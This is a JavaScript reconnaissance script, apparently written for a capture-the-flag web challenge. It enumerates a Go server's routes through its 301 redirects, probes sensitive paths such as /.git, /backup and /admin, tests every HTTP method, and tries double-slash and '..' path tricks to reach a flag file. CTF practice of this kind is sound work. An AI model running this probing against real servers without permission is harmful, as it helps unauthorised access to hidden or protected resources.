import { BASE } from './cli.mjs';

// Raw fetch, redirect: manual — Go ServeMux redirects (301) when a registered
// subtree is requested without its trailing slash. That reveals registered prefixes.
async function m(path, method = 'GET') {
  try {
    const r = await fetch(BASE + path, { method, redirect: 'manual', headers: { 'Cache-Control': 'no-store' } });
    const loc = r.headers.get('location') || '';
    const body = await r.text();
    return { s: r.status, loc, len: body.length, head: body.replace(/\s+/g, ' ').slice(0, 46) };
  } catch (e) { return { s: 0, loc: '', len: 0, head: 'ERR ' + e.message }; }
}

const cands = ['/cos', '/cos/', '/api', '/api/', '/admin', '/admin/', '/static', '/static/', '/assets',
  '/assets/', '/public', '/public/', '/files', '/files/', '/uploads', '/uploads/', '/img', '/img/',
  '/js', '/js/', '/css', '/css/', '/data', '/data/', '/backup', '/backup/', '/tmp', '/tmp/', '/log',
  '/log/', '/debug', '/debug/', '/console', '/console/', '/panel', '/panel/', '/manage', '/manage/',
  '/user', '/user/', '/users', '/users/', '/post', '/post/', '/posts', '/posts/', '/blog', '/blog/',
  '/flag', '/flag/', '/secret', '/secret/', '/storage', '/storage/', '/oss', '/s3', '/s3/', '/bucket',
  '/bucket/', '/bucketx', '/cosx', '/apix', '/cos2', '/cos-', '/.git', '/.git/', '/internal',
  '/internal/', '/private', '/private/', '/download', '/download/', '/export', '/export/', '/v1',
  '/v1/', '/v2', '/v2/', '/health', '/healthz', '/metrics', '/version', '/status'];

console.log('=== 301 oracle (registered subtree prefixes) ===');
for (const p of cands) {
  const r = await m(p);
  if (r.s >= 300 && r.s < 400) console.log(` ${r.s} ${p.padEnd(14)} -> ${r.loc}   <<< REDIRECT`);
}
console.log('--- baseline samples ---');
for (const p of ['/cos', '/api', '/api/', '/cos/', '/admin', '/nonexistentxyz', '/app.js']) {
  const r = await m(p);
  console.log(` ${String(r.s).padEnd(4)} ${p.padEnd(18)} loc=${r.loc || '-'} len=${r.len} ${r.head}`);
}

console.log('\n=== method matrix on / and /cos and /api ===');
for (const p of ['/', '/cos', '/cos/', '/api', '/api/', '/api/me', '/api/posts']) {
  const out = [];
  for (const mo of ['GET', 'HEAD', 'POST', 'PUT', 'DELETE', 'OPTIONS', 'PATCH', 'TRACE', 'CONNECT']) {
    const r = await m(p, mo);
    out.push(`${mo}:${r.s}`);
  }
  console.log(` ${p.padEnd(12)} ${out.join(' ')}`);
}

console.log('\n=== double-slash / dot canonicalisation (Go mux redirects) ===');
for (const p of ['//cos/blog-assets-1250000000/flag-part2.txt', '/cos//blog-assets-1250000000/flag-part2.txt',
  '/cos/blog-assets-1250000000//flag-part2.txt', '/./cos/blog-assets-1250000000/flag-part2.txt',
  '/cos/./blog-assets-1250000000/flag-part2.txt', '/cos/blog-assets-1250000000/./flag-part2.txt',
  '/api//me', '/api/./me', '//api/me', '/a/../api/me', '/cos/../api/me']) {
  const r = await m(p);
  console.log(` ${String(r.s).padEnd(4)} ${p.padEnd(46)} loc=${r.loc || '-'} ${r.head.slice(0, 40)}`);
}
